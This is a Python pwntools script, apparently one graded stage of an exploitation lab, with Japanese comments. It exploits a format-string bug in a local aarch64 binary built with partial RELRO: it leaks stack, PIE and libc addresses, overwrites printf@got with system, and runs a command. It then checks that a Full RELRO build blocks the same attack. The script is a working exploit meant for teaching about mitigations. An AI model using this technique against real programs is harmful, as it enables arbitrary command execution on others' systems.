"""部分 RELRO の printf@got を system に差し替える（Lv15）。"""

from .common import *

from . import marker as stage_marker

def _attack(binary_name: str) -> tuple[bool, int | None]:
    """`binary_name` に GOT 書き換えを撃ち、「(シェルが取れたか, 終了コード)」を返す。"""
    elf = ELF(binary(binary_name), checksec=False)
    libc = libc_elf()
    # %45$p が指すのは main の libc 戻り先。実行時に較正して別 glibc でも通るようにする（T141）。
    LIBC_OFF = libc_ret_offset()

    for attempt in range(1, 31):
        io = process(binary(binary_name))
        try:
            io.sendline(b"%41$p.%43$p.%45$p")
            line = io.recvline(timeout=3).decode(errors="replace").strip()
            try:
                _canary_v, ret_v, libc_v = (int(x, 16) for x in line.split("."))
            except ValueError:
                continue

            pie = pie_from_ret(elf, ret_v)
            libc_base = libc_v - LIBC_OFF
            if pie & 0xFFF or libc_base & 0xFFF or not pie or not libc_base:
                continue

            got = pie + elf.got["printf"]
            system = libc_base + libc.symbols["system"]
            payload = fmtpayload.build_payload(
                system, [got + 2 * i for i in range(3)],
                first_index=17, ptr_offset=64, terminate=True)
            if len(payload) > 256 or not clean(payload):
                continue

            log.info(f"{binary_name}: pie={pie:#x} libc={libc_base:#x} printf@got={got:#x} (attempt {attempt})")
            out = ""
            try:
                io.sendline(payload)
                io.recvline(timeout=3)          # 書き込みの echo
                io.sendline(b"id")              # scanf("%s") なので空白なしの1語
                out = io.recvall(timeout=4).decode(errors="replace")
            except (EOFError, BrokenPipeError):
                # Full RELRO 側は書き込みで SIGSEGV するので、ここに来るのが期待どおり
                out = ""
            rc = io.poll(block=True)
            return ("uid=" in out), rc
        finally:
            io.close()
    return False, None


def main() -> bool:
    """部分 RELRO の GOT を書式文字列で書き換える。

    Full RELRO（Lv12 の題材）では GOT が読み取り専用になるので、書けるのはスタックの
    戻り先だけだった。`-Wl,-z,relro,-z,lazy` にすると GOT が書けるようになるので、
    `printf@got` を `system` に差し替えてしまえる。次の `printf(buf)` が `system(buf)`
    になって、入力がそのままコマンドとして走る。

    リークは3つ。%41$p が canary、%43$p が main+0xc（PIE）、%45$p が libc の戻り先。
    """
    elf = ELF(binary("hello_aarch64_fmt_lazy"), checksec=False)
    libc = libc_elf()
    # %45$p が指すのは main の libc 戻り先。実行時に較正して別 glibc でも通るようにする（T141）。
    LIBC_OFF = libc_ret_offset()

    for attempt in range(1, 31):
        io = process(binary("hello_aarch64_fmt_lazy"))
        io.sendline(b"%41$p.%43$p.%45$p")
        line = io.recvline(timeout=3).decode(errors="replace").strip()
        try:
            _canary_v, ret_v, libc_v = (int(x, 16) for x in line.split("."))
        except ValueError:
            io.close()
            continue

        pie = pie_from_ret(elf, ret_v)
        libc_base = libc_v - LIBC_OFF
        if pie & 0xFFF or libc_base & 0xFFF or not pie or not libc_base:
            io.close()
            continue

        got = pie + elf.got["printf"]
        system = libc_base + libc.symbols["system"]
        # 上位 2 バイトは 0 のままなので 3 ハーフ。ポインタは buf+64（17 番目以降の引数）。
        payload = fmtpayload.build_payload(
            system, [got + 2 * i for i in range(3)],
            first_index=17, ptr_offset=64, terminate=True)
        if len(payload) > 256 or not clean(payload):
            io.close()
            continue

        log.success(f"pie={pie:#x} libc={libc_base:#x} printf@got={got:#x} system={system:#x} (attempt {attempt})")
        try:
            io.sendline(payload)
            echo = io.recvline(timeout=3)              # 書き込みの echo
            if not echo:
                log.warning("GOT 書き込み後の echo を受信できずタイムアウト（試行を打ち切り）")
            io.sendline(f"id;echo${{IFS}}{stage_marker(15)}${{IFS}}OK".encode())
            out = io.recvall(timeout=4).decode(errors="replace")
            print(out[-OUT_TAIL:])
            # コマンドは printf(buf) 経由で走るので、echo ではなく id の出力（uid=）と展開後マーカーの両方で判定
            ok_lazy = "uid=" in out and f"{stage_marker(15)} OK" in out
        finally:
            io.close()
        break
    else:
        log.failure("部分 RELRO 側でもシェルが取れなかった")
        return False

    # 対照: 同じペイロードを Full RELRO 版（hello_aarch64_fmt）に撃つ。GOT が
    # 起動時に読み取り専用なので %hn が SIGSEGV になり、シェルは取れないはず（T348）。
    ok_full, rc_full = _attack("hello_aarch64_fmt")
    log.info(f"Full RELRO（hello_aarch64_fmt）: シェルが取れた={ok_full} rc={rc_full}（期待は False / SIGSEGV）")
    if ok_full or rc_full not in (-11, -6):
        log.failure(f"Full RELRO の対照が期待と違う（shelled={ok_full}, rc={rc_full}）")
        return False
    if ok_lazy:
        print(stage_marker(15))
    return ok_lazy


def run() -> bool:
    return main()
